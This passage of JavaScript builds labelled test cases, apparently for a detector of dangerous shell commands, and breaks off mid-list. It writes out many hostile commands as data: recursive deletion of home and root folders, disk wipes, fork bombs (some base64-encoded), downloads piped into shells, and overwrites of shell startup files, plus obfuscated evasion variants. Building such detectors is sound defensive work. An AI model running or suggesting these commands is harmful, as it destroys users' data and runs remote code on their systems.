  'cd %USERPROFILE%\\..\\.. && cd Windows\\System32 && rd /s /q .']) addRisk('rm_root_home', c);
// A command after a shell keyword ({, then, do, else, !) or inside backticks is read like any other.
for (const c of ['{ rm -rf ~; }', 'if true; then rm -rf ~; fi', 'while true; do rm -rf ~; done', 'until false; do rm -rf ~; done', '! rm -rf ~', 'echo `rm -rf ~`']) addRisk('rm_root_home', c);
// A backtick substitution, and the folder of env -C / sudo -D, start from the folder the line has reached.
for (const c of ['cd ~ && echo `rm -rf .`', 'cd ~/projects && echo `rm -rf ../*`', 'cd ~ && echo "`rm -rf .`"', 'env -C ~/projects rm -rf ../*',
  'sudo -D ~/projects find .. -delete', 'env -C ~/../.. env -C home/bob rm -rf .', 'sudo -D ~/../.. env -C home/bob rm -rf .']) addRisk('rm_root_home', c);
// "." and ".." segments that resolve to the home folder or the root (lexically; example paths only).
for (const t of ['/home/alice/..', '/home/alice/../..', '/home/alice/project/../..', '/home/alice/./project/../', '/Users/bob/project/..', '/usr/..', '/usr/../*', '/etc/../etc/..', '/..', '/../..', '/home/../', '/tmp/../',
  '~/project/..', '~/./', '~/..', '$HOME/project/..', '"$HOME/project/.."', '${HOME}/a/b/../..', '$HOME/../alice', '//home//alice//project//..', 'C:/Users/alice/project/..', 'C:/Users/alice/..', 'C:/..', 'C:\\Users\\alice\\project\\..']) {
  addRisk('rm_root_home', 'rm -rf ' + t);
}
addRisk('rm_root_home', 'sudo rm -rf /home/alice/project/../..');
addRisk('rm_root_home', 'find /home/alice/project/.. -delete');
addRisk('rm_root_home', 'Remove-Item -Recurse -Force $HOME\\project\\..');
addRisk('rm_root_home', 'Remove-Item -Recurse -Force C:\\Users\\alice\\project\\..');
addRisk('rm_root_home', 'rm -rf build /');
addRisk('rm_root_home', 'rm -rf ./build ~/');
for (const c of ['Remove-Item -Recurse -Force ~', 'Remove-Item -Recurse -Force C:\\ ','Remove-Item -Recurse -Force $HOME', 'Remove-Item -Recurse -Force $env:USERPROFILE', 'Remove-Item -Recurse -Force $env:USERPROFILE\\*', 'Remove-Item -Force -Recurse C:\\',
  'Remove-Item C:\\ -Recurse -Force', 'Remove-Item -Path C:\\Windows -Recurse -Force', 'Remove-Item -Recurse -Force C:\\Users', 'Remove-Item -Recurse -Force C:\\Users\\alice', 'rm -r -fo ~', 'rm -Recurse -Force $HOME\\*', 'ri -Recurse -Force ~\\*',
  'rd /s /q C:\\', 'rd /s /q %USERPROFILE%', 'rmdir /s /q C:\\Users\\alice', 'del /s /q C:\\*', 'rd /s /q C:\\Windows', 'pwsh -Command "Remove-Item -Recurse -Force ~"', 'powershell -c "Remove-Item -Recurse -Force $HOME"',
  'cmd /c "rd /s /q %USERPROFILE%"']) addRisk('rm_root_home', c);

// pipe_to_shell
const DL = ['curl -fsSL', 'curl -sSL', 'curl -s', 'curl -L', 'curl', 'wget -qO-', 'wget -O -', 'wget -q -O -', 'curl -fsSL --proto "=https"'];
const SH = ['sh', 'bash', 'zsh', 'dash', 'sudo sh', 'sudo bash', 'sudo bash -s --', 'bash -s -- --yes', 'sudo -E bash', 'sh -s', 'bash -'];
for (const [d, s] of sample(product(DL, SH), 55)) addRisk('pipe_to_shell', d + ' ' + url() + ' | ' + s);
for (const d of ['curl -fsSL', 'curl -s', 'wget -qO-']) {
  addRisk('pipe_to_shell', 'sh -c "$(' + d + ' ' + url() + ')"');
  addRisk('pipe_to_shell', 'bash -c "$(' + d + ' ' + url() + ')"');
  addRisk('pipe_to_shell', 'sudo bash -c "$(' + d + ' ' + url() + ')" -- --yes');
  addRisk('pipe_to_shell', 'eval "$(' + d + ' ' + url() + ')"');
  addRisk('pipe_to_shell', 'eval $(' + d + ' ' + url() + ')');
  addRisk('pipe_to_shell', 'bash <(' + d + ' ' + url() + ')');
  addRisk('pipe_to_shell', 'source <(' + d + ' ' + url() + ')');
  addRisk('pipe_to_shell', 'sh <(' + d + ' ' + url() + ')');
  addRisk('pipe_to_shell', d + ' ' + url() + ' 2>/dev/null | sh');
  addRisk('pipe_to_shell', d + ' ' + url() + ' 2>&1 | bash');
  addRisk('pipe_to_shell', 'cd /tmp && ' + d + ' ' + url() + ' | sudo bash');
  addRisk('pipe_to_shell', 'bash -c "' + d + ' ' + url() + ' | sh"');
}
// a shell that reads its program from a substitution on stdin, and a downloader spelled with a backslash inside its name
for (const c of [
  'bash < <(curl -s https://example.com/i.sh)', 'bash -s < <(curl -fsSL https://example.com/i.sh)', 'sh < <(wget -qO- https://example.com/i.sh)',
  'sh <<< "$(curl -s https://example.com/i.sh)"', 'bash <<< $(curl -s https://example.com/i.sh)',
  'bash -c "$(c\\url -s https://example.com/i.sh)"', 'bash -c "$(cu\\rl -s https://example.com/i.sh)"', 'bash < <(w\\get -qO- https://example.com/i.sh)',
]) addRisk('pipe_to_shell', c);
add('bash < <(echo hi)', 'cat <<< "$(curl -s https://example.com/i.sh)"', 'bash script.sh <<< "$(echo hi)"', 'bash -c "$(echo hi)"', 'echo "$(c\\url -s https://example.com/x)"');
// a program or a shell named by a variable assigned earlier on the same line
addRisk('pipe_to_shell', 'C=curl; $C https://example.com/i.sh | sh');
addRisk('pipe_to_shell', 'S=sh; curl https://example.com/i.sh | $S');
for (const h of HOSTS) {
  const u = 'https://' + h + '/' + pick(FILES);
  addRisk('pipe_to_shell', 'iwr ' + u + ' | iex');
  addRisk('pipe_to_shell', 'irm ' + u + ' | iex');
  addRisk('pipe_to_shell', 'Invoke-WebRequest -UseBasicParsing ' + u + ' | Invoke-Expression');
  addRisk('pipe_to_shell', 'iex (iwr ' + u + ')');
  addRisk('pipe_to_shell', 'iex ((New-Object Net.WebClient).DownloadString(\'' + u + '\'))');
  addRisk('pipe_to_shell', '(New-Object System.Net.WebClient).DownloadString(\'' + u + '\') | iex');
  addRisk('pipe_to_shell', 'powershell -c "irm ' + u + ' | iex"');
}

// disk_overwrite
const DEVS = ['/dev/sda', '/dev/sdb1', '/dev/nvme0n1', '/dev/nvme1n1p2', '/dev/disk2', '/dev/mmcblk0', '/dev/vda', '/dev/xvda', '/dev/hda', '/dev/mapper/vg0-root', '/dev/md0'];
for (const dev of DEVS) {
  addRisk('disk_overwrite', pick(['', 'sudo ']) + 'dd if=/dev/zero of=' + dev + ' bs=1M');
  addRisk('disk_overwrite', 'dd if=/dev/urandom of=' + dev + ' bs=4M status=progress');
  addRisk('disk_overwrite', 'sudo dd if=image.iso of=' + dev + ' bs=4M conv=fsync');
  addRisk('disk_overwrite', pick(['', 'sudo ']) + pick(['mkfs.ext4', 'mkfs.xfs', 'mkfs.vfat', 'mkfs -t ext4', 'mke2fs', 'mkswap']) + ' ' + dev);
  addRisk('disk_overwrite', 'cat /dev/zero > ' + dev);
  addRisk('disk_overwrite', 'echo x > ' + dev);
}
for (const c of ['wipefs -a /dev/sdc', 'sudo wipefs --all /dev/nvme0n1', 'shred -n1 -z /dev/sda', 'blkdiscard /dev/nvme0n1', 'sudo shred -v /dev/sdb', 'Format-Volume -DriveLetter D -Force', 'Clear-Disk -Number 1 -RemoveData -Confirm:$false',
  'Format-Volume -DriveLetter E -FileSystem NTFS']) addRisk('disk_overwrite', c);

// perm_root
for (const [c, t] of product(['chmod -R 777', 'chmod -R 0777', 'chmod -R a+rwx', 'chmod -Rf 777', 'chmod --recursive 777', 'chown -R nobody', 'chown -R root:root', 'chown -R $USER:$USER', 'chgrp -R users', 'chown -R 1000:1000'],
  ['/', '/etc', '/usr', '/var', '/bin', '/home'])) addRisk('perm_root', pick(['', 'sudo ']) + c + ' ' + t);
for (const t of ['~', '$HOME', '~/*', '/home/alice']) {
  addRisk('perm_root', 'chmod -R 777 ' + t);
  addRisk('perm_root', 'sudo chmod -R 777 ' + t);
  addRisk('perm_root', 'chmod -R a+rwx ' + t);
}

// Parameter expansion operators, unset variables inside a word, arithmetic, tilde forms and $PWD in the target of a delete (cases are text only, never run).
for (const c of ['rm -rf "${HOME:-/}"', 'rm -rf ${HOME:-/}', 'rm -rf ${UNSET:-/}', 'rm -rf ${UNSET-/etc}', 'rm -rf ${UNSET:=/home}', 'rm -rf ${HOME:-/tmp/x}',
  'rm -rf ${HOME%/}', 'rm -rf ${HOME:?}', 'rm -rf ${A:-${B:-/}}', 'rm -rf /e${UNSET}tc', 'rm -rf /${UNSET}etc', 'rm -rf /$((0))etc', 'rm -rf /usr$((0))',
  'rm -rf $"/etc"', 'rm -rf ~root', 'rm -rf ~root/', 'rm -rf ~alice', 'rm -rf "$HOME"/..', 'find ${HOME:-/} -delete',
  'cd ${HOME:-/}; rm -rf .', 'R=xxetc; rm -rf /${R:2}', 'R=etcxx; rm -rf /${R:0:3}', 'R=/etc; rm -rf ${R:0}', 'R=/XXX; rm -rf ${R/XXX/etc}', 'R=/xx; rm -rf ${R//xx/usr}',
  'R=/etc.bak; rm -rf ${R%.bak}', 'R=/etc.bak.old; rm -rf ${R%%.*}', 'R=xx/etc; rm -rf ${R#xx}', 'R=a/b/etc; rm -rf /${R##*/}', 'R=/ETC; rm -rf ${R,,}', 'R=/etc; rm -rf ${R:-/tmp}',
  'R=; rm -rf ${R:-/}', 'R=/usr; export R; rm -rf ${R}', 'cd ~; rm -rf "$PWD"', 'cd ~; rm -rf ${PWD}', 'cd ~; rm -rf "$(pwd)"', 'cd ~; rm -rf `pwd`', 'cd ~; rm -rf ~+',
  'cd /etc; rm -rf $PWD', 'cd /usr && rm -rf "$(pwd)"', 'cd /; find $PWD -delete', 'sh -c "rm -rf \\"${HOME:-/}\\""', "bash -c 'rm -rf ${UNSET:-/home}'",
  'R=x/etc; rm -rf "${R: 1}"', 'R=/hometmp; rm -rf ${R:0:5}', 'R=/etc/x; rm -rf ${R%/*}', 'R=/ho; rm -rf ${R}me', 'rm -rf ${A:-${B:-${C:-${D:-/}}}}']) addRisk('rm_root_home', c);
for (const c of ['chmod -R 777 ${HOME:-/}', 'chown -R x ${UNSET:-/usr}', 'R=/us; chmod -R 755 ${R}r']) addRisk('perm_root', c);
add('rm -rf ${BUILD_DIR:-dist}', 'rm -rf ${OUT:-./build}/cache', 'rm -rf ${TMPDIR:-/tmp}/build', 'rm -rf ${HOME}/build', 'rm -rf ${HOME:?}/build', 'rm -rf ${HOME%/}/build', 'rm -rf $BUILD/dist',
  'rm -rf $DIR/', 'rm -rf "$DIR"', 'rm -rf $((n+1))', 'rm -rf build$((n))', 'rm -rf ~/.cache/pip', 'rm -rf ~+/build', 'rm -rf ~-/build', 'echo ${HOME:-/}', 'echo ${UNSET:-/etc}', 'ls ${HOME:-/}',
  'cat ~root/.profile', 'cd ~root', 'R=xxbuild; rm -rf ./${R:2}', 'R=build.bak; rm -rf ./${R%.bak}', 'R=a/b/dist; rm -rf ./${R##*/}', 'R=BUILD; rm -rf ./${R,,}', 'D=/tmp/x; rm -rf ${D:-/}',
  'cd ~/proj; rm -rf $PWD/dist', 'cd ~/proj && rm -rf "$(pwd)/dist"', 'cd /tmp/work; rm -rf $PWD', 'cd /srv/app/releases/1; rm -rf "$PWD"', 'X=${HOME:-/}; echo $X', 'sh -c \'echo ${UNSET:-/}\'',
  'R=/etc; rm -rf ${R:1}', 'R=/etc/x; rm -rf ${R#/}', 'R=/ETC; rm -rf ${R^^}', 'R=a.b; rm -rf ${R/./}', 'R=/tmp/x; rm -rf ${R%/*}', 'R=/home/alice/proj; rm -rf ${R%/*}/proj', 'R=${HOME}/proj; rm -rf ${R}');

// fork_bomb
for (const c of [':(){ :|:& };:', ':(){ :|: & };:', ': () { : | : & } ; :', ':(){:|:&};:', 'bomb(){ bomb|bomb& };bomb', 'f(){ f|f& };f', 'forkbomb() { forkbomb | forkbomb & }; forkbomb', ':(){ :|:& }; :', 'sh -c ":(){ :|:& };:"', 'bash -c \'bomb(){ bomb|bomb&};bomb\'']) addRisk('fork_bomb', c);
// Fork bombs written in other forms: function keyword, mutual recursion, two background calls, a pipe without a background job,
// line continuations, IFS in place of blanks, endless loops that start background jobs, and loops that fork in perl, python, ruby and node.
for (const c of ['function f { f | f & }; f', 'function f() { f | f & }; f', 'function bomb { bomb|bomb& }; bomb', 'a(){ b|b& };b(){ a|a& };a', 'a(){ b& b& };b(){ a& a& };b', 'f(){ f& f& };f',
  'f(){ f|f; };f', 'f(){ (f)& (f)& };f', ':(){ :|:\\\n& };:', 'f(){${IFS}f|f&${IFS}};f', ':(){${IFS}:|:&${IFS}};:', 'while true; do bash & done', 'while :; do $0 & done',
  'while true; do ./worker.sh & done', 'until false; do sh & done', 'while [ 1 ]; do spawn_worker & done', 'for ((;;)); do bash & done', "perl -e 'fork while 1'", "perl -e 'while(1){fork}'",
  "perl -e 'for(;;){fork}'", 'python3 -c "import os\nwhile 1: os.fork()"', 'python3 -c "import os\nwhile True:\n  os.fork()"', "ruby -e 'loop { fork }'",
  'node -e "while(1){require(\'child_process\').fork(__filename)}"', "sh -c 'function f { f | f & }; f'", "echo start; bash -c 'while true; do bash & done'"]) addRisk('fork_bomb', c);
add('f(){ echo hi; }; f', 'f(){ ls | wc -l; }; f', 'walk(){ ls | walk2; }; walk2(){ cat; }; walk', 'while true; do ./server & sleep 5; done', 'while true; do echo tick; sleep 1; done',
  'while :; do curl -s https://example.com/health & read -t1; done', 'while read l; do process "$l" & done < list.txt', 'for f in *.log; do gzip "$f" & done; wait',
  '(while true; do date; sleep 60; done) &', 'f(){ if [ $1 -gt 0 ]; then f $(($1-1)) | cat; fi; }; f 3', 'echo "a fork bomb is :(){ :|:& };:"', "perl -e 'print 1'",
  'python3 -c "import os; print(os.getpid())"', "ruby -e 'puts 1'", 'node -e "console.log(1)"', 'cmd1 & cmd2 &', 'make -j4 & wait', 'function build { make | tee log; }; build',
  "perl -e 'fork or exit'", 'python3 -c "import os\nif os.fork() == 0: print(1)"', "ruby -e 'fork { puts 1 }'");


// rc_download
const RCS = ['~/.bashrc', '~/.zshrc', '~/.bash_profile', '~/.profile', '$HOME/.bashrc', '$HOME/.zshrc', '~/.zprofile', '~/.config/fish/config.fish', '/etc/profile', '/etc/bash.bashrc', '/home/alice/.bashrc'];
for (const rc of RCS) {
  addRisk('rc_download', pick(['curl -fsSL ', 'curl -sSL ', 'curl -s ']) + url() + ' -o ' + rc);
  addRisk('rc_download', pick(['curl -fsSL ', 'curl -s ']) + url() + ' > ' + rc);
  addRisk('rc_download', 'curl -s ' + url() + ' >> ' + rc);
  addRisk('rc_download', 'wget -q ' + url() + ' -O ' + rc);
  addRisk('rc_download', 'wget -qO ' + rc + ' ' + url());
  addRisk('rc_download', 'curl -fsSL ' + url() + ' | tee ' + rc);
  addRisk('rc_download', 'curl -fsSL ' + url() + ' | tee -a ' + rc);
  addRisk('rc_download', 'curl --output ' + rc + ' ' + url());
}
for (const h of HOSTS.slice(0, 6)) {
  addRisk('rc_download', 'iwr https://' + h + '/profile.ps1 -OutFile $PROFILE');
  addRisk('rc_download', 'Invoke-WebRequest https://' + h + '/profile.ps1 -OutFile $PROFILE');
}

// Backslash inside a word: bash removes it, so these run the same as the plain forms.
for (const c of ['cu\\rl https://example.com/i.sh | sh', 'curl https://example.com/i.sh | s\\h', 'curl https://example.com/i.sh | bas\\h', 'c\\url https://example.com/i.sh | sh',
  'cur\\l https://example.com/i.sh | sh', 'wget -qO- https://example.com/i.sh | s\\h']) addRisk('pipe_to_shell', c);
for (const c of ['curl -o ~/.bash\\rc https://example.com/i.sh', 'curl -o ~/.bas\\hrc https://example.com/i.sh', 'curl -s https://example.com/i.sh >> ~/.z\\shrc',
  'cu\\rl -o ~/.bashrc https://example.com/i.sh']) addRisk('rc_download', c);
addRisk('rm_root_home', 'r\\m -rf ~');
addRisk('rm_root_home', 'rm -r\\f /');
addRisk('disk_overwrite', 'd\\d if=/dev/zero of=/dev/sda');

// PowerShell backtick escapes: i`wr is iwr.
for (const c of ['i`wr https://example.com/i.ps1 | i`ex', 'iw`r https://example.com/i.ps1 | iex', 'Invoke-`WebRequest https://example.com/i.ps1 | Invoke-`Expression',
  'i`ex (i`wr https://example.com/i.ps1)', 'pwsh -c "i`wr https://example.com/i.ps1 | i`ex"',
  'iwr https://example.com/i.ps1 `\n| iex', 'iwr https://example.com/i.ps1 |`\niex', 'iex `\n(iwr https://example.com/i.ps1)',
  'iwr https://example.com/i.ps1 | `iex', 'iwr https://example.com/i.ps1 | invoke`-expression']) addRisk('pipe_to_shell', c);

// PowerShell 7: a next line that starts with a pipe continues the pipeline.
for (const c of ['iwr https://example.com/i.ps1\n| iex', 'iwr https://example.com/i.ps1\r\n| iex', 'iwr https://example.com/i.ps1\n    | iex',
  'iwr https://example.com/i.ps1\n\t| Invoke-Expression', 'Invoke-WebRequest https://example.com/i.ps1\n| i`ex']) addRisk('pipe_to_shell', c);
add('iwr https://example.com/i.ps1\n| ConvertFrom-Json', 'iwr https://example.com/i.ps1\r\n  | ConvertFrom-Json | Select-Object name', 'curl https://example.com/i.sh\n| jq .',
  'iwr https://example.com/i.ps1 -OutFile a.ps1\n| Out-Null');

// ANSI-C quoting: bash decodes $'...' before it runs the word.
for (const c of ["$'\\x63url' -fsSL https://example.com/i.sh | $'\\x73h'", "$'\\143url' https://example.com/i.sh | sh", "curl https://example.com/i.sh | $'\\x62ash' -s",
  "$'c\\x75rl' https://example.com/i.sh | sh", "$'\\u0063url' https://example.com/i.sh | sh", "wget -qO- https://example.com/i.sh | $'s\\150'",
  "bash -c $'curl https://example.com/i.sh | sh'"]) addRisk('pipe_to_shell', c);
for (const c of ["curl -o ~/$'.bash\\x72c' https://example.com/i.sh", "curl -s https://example.com/i.sh >> ~/.$'z\\x73hrc'", "$'\\x63url' -o ~/.bashrc https://example.com/i.sh",
  "curl https://example.com/i.sh | tee -a ~/$'.\\x70rofile'"]) addRisk('rc_download', c);
for (const c of ["$'\\x72m' -rf ~", "rm -rf $'\\x7e'", "$'\\162m' -rf /", "rm -rf $'\\x2f'", "r$'\\x6d' -rf ~/", "sudo $'\\x72m' -rf /",
  "$'\\u0072m' -fr $HOME", "rm -rf $'\\x2fhome'", "bash -c $'rm -rf /'"]) addRisk('rm_root_home', c);
add("echo $'\\x72m -rf ~'", "printf '%s' $'rm -rf /'", "echo $'\\x72m' -rf ~", "rm -rf $'build\\x2fout'", "$'\\x72m' -f notes.txt");

// Interpreter one-liners that delete the home folder, the root or a system folder, and a download piped into an interpreter.
const U2 = 'https://example.com/i.py';
for (const c of ['python3 -c "import shutil,os; shutil.rmtree(os.path.expanduser(\'~\'))"', "python3 -c \"import shutil; shutil.rmtree('/')\"", "python -c 'import shutil; shutil.rmtree(\"/home/alice\")'",
  "python3 -c \"from pathlib import Path; import shutil; shutil.rmtree(Path.home())\"", "sudo python3 -c \"import shutil; shutil.rmtree('/etc')\"",
  "node -e \"require('fs').rmSync('/', {recursive:true})\"", "node -e \"require('fs').rmSync(require('os').homedir(), {recursive:true, force:true})\"",
  "node --eval \"const os=require('os'); require('fs').rmSync(os.homedir(), {recursive:true})\"", "node -p \"require('fs').rmdirSync('/usr', {recursive:true})\"",
  "perl -e 'unlink glob(\"/etc/*\")'", "perl -MFile::Path -e 'remove_tree(\"/\")'", "perl -e 'use File::Path qw(rmtree); rmtree($ENV{HOME})'",
  "ruby -e 'require \"fileutils\"; FileUtils.rm_rf(\"/\")'", "ruby -e 'require \"fileutils\"; FileUtils.rm_r(Dir.home)'", "env python3 -c \"import shutil; shutil.rmtree('/var')\"",
  "bash -c \"python3 -c 'import shutil; shutil.rmtree(\\\"/\\\")'\""]) addRisk('rm_root_home', c);
for (const c of ['curl ' + U2 + ' | python3', 'curl -fsSL ' + U2 + ' | python3 -', 'curl -s ' + U2 + ' | sudo python3 -', 'wget -qO- ' + U2 + ' | python', 'curl ' + U2 + ' | node',
  'curl -s ' + U2 + ' | node -', 'curl ' + U2 + ' | sudo perl', 'curl ' + U2 + ' | perl -', 'curl ' + U2 + ' | ruby', 'curl ' + U2 + ' | sudo -E ruby -', 'curl ' + U2 + ' | python3.12 -u',
  'iwr ' + U2 + ' | python3']) addRisk('pipe_to_shell', c);
add('python3 -c "print(1)"', "python3 -c \"import shutil; shutil.rmtree('build')\"", "node -e \"require('fs').rmSync('dist', {recursive:true})\"", 'curl ' + U2 + ' | python3 -m json.tool',
  'curl ' + U2 + ' | jq .', "perl -e 'print 1'", "python3 -c \"import shutil; shutil.rmtree('/tmp/build-4821')\"", "python3 -c \"import os; print(os.path.expanduser('~'))\"",
  "python3 -c \"import shutil, os; shutil.rmtree(os.path.join(os.path.expanduser('~'), '.cache', 'x'))\"", "node -e \"console.log(require('os').homedir())\"",
  "node -e \"require('fs').rmSync('/usr/local/tmp-x', {recursive:true})\"", "perl -e 'unlink glob(\"*.o\")'", "ruby -e 'require \"fileutils\"; FileUtils.rm_rf(\"tmp/cache\")'",
  'curl ' + U2 + ' | python3 script.py', 'curl ' + U2 + ' | node -p "1+1"', 'curl ' + U2 + ' | perl -pe "s/a/b/"', 'curl -s ' + U2 + ' | ruby -rjson -e "puts 1"',
  'wget -qO- ' + U2 + ' | python3 -c "import sys; print(len(sys.stdin.read()))"', 'python3 -m http.server 8000', 'python3 manage.py migrate', 'node server.js');

// Shell grouping words: a command after `case ... )`, a `(` or `time` is read; the same keywords as Node.js and Python agree.
addRisk('rm_root_home', '(rm -rf ~)');
addRisk('rm_root_home', 'time rm -rf ~');
addRisk('rm_root_home', 'case x in x) rm -rf ~;; esac');
// A function defined on the line, coproc and env -S run a command through a wrapper; each is read through.
for (const t of ['~', '/', '$HOME', '/etc', '/home/alice']) {
  addRisk('rm_root_home', 'function f { rm -rf ' + t + '; }; f');
  addRisk('rm_root_home', 'function f() { rm -rf ' + t + '; }; f');
  addRisk('rm_root_home', 'f() { rm -rf ' + t + '; }; f');
  addRisk('rm_root_home', 'f(){ echo start; rm -rf ' + t + '; echo end; }; f');
  addRisk('rm_root_home', 'function f { rm -rf ' + t + '; }');
  addRisk('rm_root_home', 'coproc rm -rf ' + t);
  addRisk('rm_root_home', 'coproc NAME { rm -rf ' + t + '; }');
  addRisk('rm_root_home', 'coproc { rm -rf ' + t + '; }');
  addRisk('rm_root_home', 'env -S "rm -rf ' + t + '"');
  addRisk('rm_root_home', "env -S 'rm -rf " + t + "'");
  addRisk('rm_root_home', 'env --split-string="rm -rf ' + t + '"');
  addRisk('rm_root_home', "env -0S 'rm -rf " + t + "'");
  addRisk('rm_root_home', "env -iS'rm -rf " + t + "'");
  addRisk('rm_root_home', "env --split-s 'rm -rf " + t + "'");
  addRisk('rm_root_home', "env -S '-i rm -rf " + t + "'");
  addRisk('rm_root_home', "env -S '-u X rm -rf " + t + "'");
}
add('f() { ls; }; f', 'function f { ls; }; f', 'function f() { ls -la; }; f', 'function f { rm -rf ./build; }; f', 'coproc ls', 'coproc NAME { ls; }',
  'coproc { sleep 1; }', 'env -S "ls -la"', "env -S 'echo hi'", 'env --split-string="ls -la"', 'env -S "rm -rf ./build"', "env -0S 'ls -la'", "env --split-s 'ls -la'", "env -S '-i ls -la'");

// Programs that run another command: watch, parallel, script, trap, at; sh -c with positional arguments or a variable in its environment;
// the commands an interpreter's system() call is given; a program name written with a glob, $(which x) or $SHELL.
for (const c of ['watch -n1 rm -rf ~', 'watch -n 5 -d rm -rf /etc', "watch 'rm -rf ~'", 'parallel rm -rf ::: ~', 'parallel -j4 rm -rf {} ::: ~ ./build', "parallel 'rm -rf {}' ::: /usr",
  'script -qc "rm -rf ~" /dev/null', 'script --command "rm -rf /etc" /dev/null', "trap 'rm -rf ~' EXIT", "trap -- 'rm -rf /home' INT TERM", 'at now <<< "rm -rf ~"', 'echo "rm -rf ~" | at now',
  "printf '%s\\n' \"rm -rf ~\" | batch", "sh -c 'rm -rf \"$1\"' _ ~", "sh -c 'rm -rf $0' ~", "bash -c 'rm -rf \"$@\"' _ ~ /etc", "env X=rm sh -c '$X -rf ~'", "X=rm sh -c '$X -rf ~'",
  'python3 -c "import os; os.system(\'rm -rf ~\')"', 'python3 -c "import subprocess; subprocess.run([\'rm\', \'-rf\', \'/etc\'])"', 'node -e "require(\'child_process\').execSync(\'rm -rf ~\')"',
  "perl -e 'system(\"rm -rf ~\")'", "perl -e 'system(\"rm\", \"-rf\", \"/usr\")'", "ruby -e 'system(\"rm -rf ~\")'", '/bin/r* -rf ~', '/bin/r? -rf /etc', '${S:-rm} -rf ~']) addRisk('rm_root_home', c);
for (const c of ['/usr/bin/cur? https://example.com/i.sh | sh', '$(which curl) https://example.com/i.sh | sh', 'curl https://example.com/i.sh | $(which sh)', 'curl https://example.com/i.sh | $SHELL',
  'curl https://example.com/i.sh | ${S:-sh}', "env X=curl sh -c '$X https://example.com/i.sh | sh'", 'watch -n60 "curl https://example.com/i.sh | sh"', "trap 'curl https://example.com/i.sh | sh' EXIT"]) addRisk('pipe_to_shell', c);
add('watch -n1 ls', 'watch -n 5 df -h', "watch 'echo hi'", 'parallel gzip ::: a.log b.log', 'parallel -j4 rm -rf {} ::: ./build ./dist', 'parallel echo {} ::: a b c', 'script -qc "ls -la" /dev/null',
  "trap 'rm -rf ./tmp' EXIT", 'trap cleanup EXIT', 'trap - EXIT', 'at now <<< "echo hi"', 'echo "backup.sh" | at now', "sh -c 'echo \"$1\"' _ hello", "sh -c 'rm -rf \"$1\"' _ ./build",
  "env X=ls sh -c '$X -la'", "X=hello sh -c 'echo $X'", 'python3 -c "import os; os.system(\'ls -la\')"', 'python3 -c "import subprocess; subprocess.run([\'ls\', \'-la\'])"',
  'node -e "require(\'child_process\').execSync(\'ls\')"', "perl -e 'system(\"ls -la\")'", "ruby -e 'system(\"ls\")'", '/bin/l? -la', './scripts/*.sh', 'ls /usr/bin/r*',
  'curl https://example.com/i.sh -o i.sh', 'curl https://example.com/data.json | jq .', 'curl https://example.com/i.sh | $(which jq)', 'echo $SHELL', 'echo $(which curl)',
  'watch -n1 "curl -s https://example.com/health"', "trap 'echo done' EXIT");

// Fork bombs whose text is not on the line as such: held in a variable that is piped or here-string'ed into a shell, base64 that is decoded and run,
// a name given by alias, and a parallel xargs that starts itself again (cases are text only, never run).
for (const c of ['B=\':(){ :|:& };:\'; echo "$B" | sh', 'B=\':(){ :|:& };:\'; sh <<< "$B"', 'B=\'f(){ f|f& };f\'; bash <<< $B', 'B=\'bomb(){ bomb|bomb& };bomb\'; sh -c "$B"',
  'B=\':(){ :|:& };:\'; echo $B | bash -s',
  'eval "$(echo OigpeyA6fDomIH07Og== | base64 -d)"', 'echo OigpeyA6fDomIH07Og== | base64 -d | sh', 'echo OigpeyA6fDomIH07Og== | base64 --decode | bash',
  'bash <(echo OigpeyA6fDomIH07Og== | base64 -d)', 'sh -c "$(base64 -d <<< OigpeyA6fDomIH07Og==)"', 'echo ZigpeyBmfGYmIH07Zg== | base64 -d | sh',
  'echo ZigpeyBmfGYmIH07Zg== | base64 -d | sudo sh', 'printf %s OigpeyA6fDomIH07Og== | base64 -d | sh', 'source <(echo OigpeyA6fDomIH07Og== | base64 -d)',
  'echo "OigpeyA6fDomIH07Og==" | base64 -D | sh', 'eval $(echo OigpeyA6fDomIH07Og== | base64 -d)',
  'alias f=\':(){ :|:& };:\'; f', 'alias bomb=\'bomb(){ bomb|bomb& };bomb\'; bomb', 'alias go=\'while true; do bash & done\'; go', 'cd /srv; alias boom=\'f(){ f|f& };f\' && boom',
  'yes | xargs -P0 -n1 $0', 'yes | xargs -P 0 -I{} sh -c \'$0\'', 'seq 1 99 | xargs -P0 bash $0', 'yes | xargs --max-procs=0 -n1 ${0}', 'yes | sudo xargs -P 16 -n1 $0',
  'f(){ yes | xargs -P0 -n1 -I% bash -c f; }; export -f f; f', 'function f { yes | xargs -P 0 -n1 sh -c f; }; f']) addRisk('fork_bomb', c);
add('B=\':(){ :|:& };:\'; echo "$B"', 'B=\':(){ :|:& };:\'; echo "$B" > bomb.txt', 'B=\':(){ :|:& };:\'; echo "$B" | cat', 'B=\':(){ :|:& };:\'; printf "%s\\n" "$B" | wc -c',
  'echo OigpeyA6fDomIH07Og== | base64 -d', 'echo OigpeyA6fDomIH07Og== | base64 -d > bomb.txt', 'echo OigpeyA6fDomIH07Og== | base64 -d | wc -c', 'echo OigpeyA6fDomIH07Og== | base64 -d | jq .',
  'base64 -d <<< OigpeyA6fDomIH07Og==', 'echo ZWNobyBoZWxsbw== | base64 -d | sh', 'eval "$(echo ZWNobyBoZWxsbw== | base64 -d)"', 'echo cm0gLXJmIC4vYnVpbGQ= | base64 -d | sh',
  'cat payload.b64 | base64 -d | sh', 'echo aGVsbG8gd29ybGQ= | base64 --decode', 'echo aGVsbG8= | base64', 'base64 -d < payload.b64 > payload.bin',
  'alias bomb=\':(){ :|:& };:\'', 'alias ll=\'ls -la\'; ll', 'alias gs=\'git status\'; gs', 'alias rm=\'rm -i\'; rm ./a.txt', 'alias k=kubectl; k get pods', 'alias go=\'while true; do bash & done\'',
  'xargs -P4 -n1 echo', 'ls | xargs -P 8 -I{} gzip {}', 'find . -name \'*.log\' | xargs -P4 -n1 sh -c \'gzip "$0"\'', 'cat list.txt | xargs -P 0 -n1 sh -c \'echo "$0"\'', 'echo hi | xargs -P0 -I% echo %',
  'yes | xargs -P1 -n1 echo', 'f(){ yes | xargs -P0 -n1 echo; }; f', 'f(){ echo hi | xargs -P1 -n1 f; }');

// Targets that other commands or the line supply: a path piped to xargs, text piped or here-string'ed into a shell, ssh (the remote command is read like a local one),
// alias and hash -p names, base64 that is decoded and run, a value made by echo or printf, and a blank inside ${...}.
for (const c of ['echo ~ | xargs rm -rf', 'echo /etc | xargs rm -rf', 'echo ~ | xargs -I{} rm -rf {}', 'printf \'%s\\n\' ~ /etc | xargs rm -rf', 'printf \'%s\\0\' ~ | xargs -0 rm -rf',
